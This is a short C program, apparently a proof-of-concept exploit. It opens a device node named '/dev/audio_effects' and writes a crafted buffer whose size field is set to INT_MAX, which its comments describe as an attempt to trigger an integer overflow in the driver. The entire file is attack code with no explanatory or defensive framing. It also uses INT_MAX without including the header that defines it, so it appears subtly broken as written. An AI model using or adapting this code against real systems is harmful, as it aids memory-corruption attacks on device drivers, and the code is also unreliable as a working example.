#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>

#define MAX_EFFECTS 100

int main() {
    int fd = open("/dev/audio_effects", O_WRONLY);
    if (fd < 0) {
        perror("Failed to open device");
        return 1;
    }

    // Crafting a buffer that will cause an integer overflow
    char buf[sizeof(int) * 2 + 1];
    int effect_id = 1;
    int param_size = INT_MAX; // This will cause overflow

    memcpy(buf, &effect_id, sizeof(int));
    memcpy(buf + sizeof(int), &param_size, sizeof(int));

    // Attempt to write the crafted buffer
    if (write(fd, buf, sizeof(buf)) < 0) {
        perror("Write failed");
    }

    close(fd);
    return 0;
}
